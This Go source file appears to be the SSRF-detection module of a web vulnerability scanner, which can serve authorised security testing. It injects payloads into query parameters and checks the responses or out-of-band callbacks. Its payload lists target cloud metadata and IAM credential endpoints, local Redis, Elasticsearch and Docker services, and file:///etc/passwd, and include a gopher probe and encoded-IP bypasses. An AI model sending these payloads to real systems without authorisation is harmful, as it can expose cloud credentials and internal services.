package webvuln

import (
	"context"
	"io"
	"net/url"
	"strings"
	"sync"
	"time"

	"the_almighty/internal/httpengine"
	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

type ssrfScanner struct{}

func NewSSRFScanner() Scanner       { return &ssrfScanner{} }
func (s *ssrfScanner) Name() string { return "ssrf" }

// Blind SSRF detection is handled by the shared AcuMonitor OOB manager (oob.go).

// ── SSRF payloads ─────────────────────────────────────────────────────────────

// ssrfMetadataPayloads contain cloud IMDS / internal service targets.
// These are used for fingerprint-based (non-OOB) detection.
type ssrfTarget struct {
	url         string
	fingerprint string // expected substring in response
	cloud       string
}

var ssrfMetadataTargets = []ssrfTarget{
	// AWS
	{"http://169.254.169.254/latest/meta-data/", "ami-id", "aws"},
	{"http://169.254.169.254/latest/meta-data/iam/security-credentials/", "Type", "aws"},
	// GCP
	{"http://metadata.google.internal/computeMetadata/v1/", "project", "gcp"},
	{"http://169.254.169.254/computeMetadata/v1/", "project", "gcp"},
	// Azure
	{"http://169.254.169.254/metadata/instance?api-version=2021-01-01", "subscriptionId", "azure"},
	// DigitalOcean
	{"http://169.254.169.254/metadata/v1/", "droplet", "digitalocean"},
	// Internal services
	{"http://127.0.0.1:6379/", "PONG", "redis"}, // Redis
	{"http://127.0.0.1:9200/", "cluster_name", "elasticsearch"},
	{"http://127.0.0.1:2375/", "Docker", "docker-api"}, // Docker daemon
	// File read
	{"file:///etc/passwd", "root:x:", "lfi-ssrf"},
}

// ssrfParamPayloads are the value strings to inject into parameters.
var ssrfParamPayloads []string

func init() {
	base := []string{
		"http://169.254.169.254/latest/meta-data/",
		"http://169.254.169.254/computeMetadata/v1/",
		"http://metadata.google.internal/computeMetadata/v1/",
		"http://169.254.169.254/metadata/instance?api-version=2021-01-01",
		"http://127.0.0.1/",
		"http://127.0.0.1:22/",
		"http://127.0.0.1:6379/",
		"http://127.0.0.1:9200/",
		"http://localhost/",
		"http://[::1]/",
		"http://0177.0.0.1/", // octal IP bypass
		"http://0x7f000001/", // hex IP bypass
		"http://2130706433/", // decimal IP bypass (127.0.0.1)
		"file:///etc/passwd",
		"file:///etc/hostname",
		"gopher://127.0.0.1:6379/_PING",
	}
	ssrfParamPayloads = append(ssrfParamPayloads, base...)
}

// ── Scanner ───────────────────────────────────────────────────────────────────

func (s *ssrfScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	oob := defaultOOB() // shared AcuMonitor-style OOB listener

	var findings []types.Finding
	var mu sync.Mutex
	var wg sync.WaitGroup
	sem := make(chan struct{}, 10)

	report := func(f types.Finding) {
		mu.Lock()
		findings = append(findings, f)
		mu.Unlock()
	}

	for _, ep := range endpoints {
		wg.Add(1)
		sem <- struct{}{}
		go func(endpoint string) {
			defer wg.Done()
			defer func() { <-sem }()

			u, err := url.Parse(endpoint)
			if err != nil || len(u.Query()) == 0 {
				return
			}

			for param := range u.Query() {
				// ── 1. Fingerprint-based cloud IMDS ──────────────────────────
				for _, t := range ssrfMetadataTargets {
					fuzzedURL := buildFuzzedURL(u, param, t.url)
					hit, body := checkSSRFFingerprint(ctx, fuzzedURL, t.fingerprint, t.cloud)
					if hit {
						report(types.Finding{
							Type:  "ssrf",
							Value: fuzzedURL,
							Meta: map[string]any{
								"parameter": param,
								"payload":   t.url,
								"type":      "fingerprint-based",
								"cloud":     t.cloud,
								"evidence":  truncate(body, 200),
							},
						})
						logger.Info("webvuln: SSRF(fingerprint) found at %s param=%s cloud=%s", endpoint, param, t.cloud)
						goto nextParam
					}
				}

				// ── 2. OOB / blind SSRF via shared AcuMonitor listener ───────
				if oob.Ready() {
					if token, cbURL, ok := oob.Register("ssrf", endpoint, param, "query"); ok {
						fuzzedURL := buildFuzzedURL(u, param, cbURL)
						if resp, err := httpengine.Get(ctx, httpengine.Default, fuzzedURL, nil); err == nil {
							resp.Body.Close()
						}
						if hit, got := oob.Collect(token, 3*time.Second); got {
							report(types.Finding{
								Type:  "ssrf",
								Value: fuzzedURL,
								Meta: map[string]any{
									"parameter":   param,
									"payload":     cbURL,
									"type":        "oob-blind",
									"remote_addr": hit.RemoteAddr,
								},
							})
							logger.Info("webvuln: SSRF(OOB) callback received from %s for param=%s",
								hit.RemoteAddr, param)
							goto nextParam
						}
					}
				}

			nextParam:
			}
		}(ep)
	}

	wg.Wait()
	return findings
}

// checkSSRFFingerprint sends the payload and looks for a fingerprint in the response.
// For GCP, it also injects the required Metadata header.
func checkSSRFFingerprint(ctx context.Context, fuzzURL, fingerprint, cloud string) (bool, string) {
	tCtx, cancel := context.WithTimeout(ctx, 10*time.Second)
	defer cancel()

	extraHeaders := map[string]string{}
	if cloud == "gcp" {
		extraHeaders["Metadata-Flavor"] = "Google"
	}
	if cloud == "azure" {
		extraHeaders["Metadata"] = "true"
	}

	resp, err := httpengine.Get(tCtx, httpengine.Default, fuzzURL, extraHeaders)
	if err != nil {
		return false, ""
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	if err != nil {
		return false, ""
	}
	bodyStr := string(body)

	if fingerprint == "" {
		// No fingerprint = no reliable proof of fetch (a reflective endpoint that
		// echoes the payload would false-positive). Rely on OOB-blind SSRF instead.
		return false, ""
	}
	return strings.Contains(bodyStr, fingerprint) ||
		strings.Contains(strings.ToLower(bodyStr), strings.ToLower(fingerprint)), bodyStr
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}
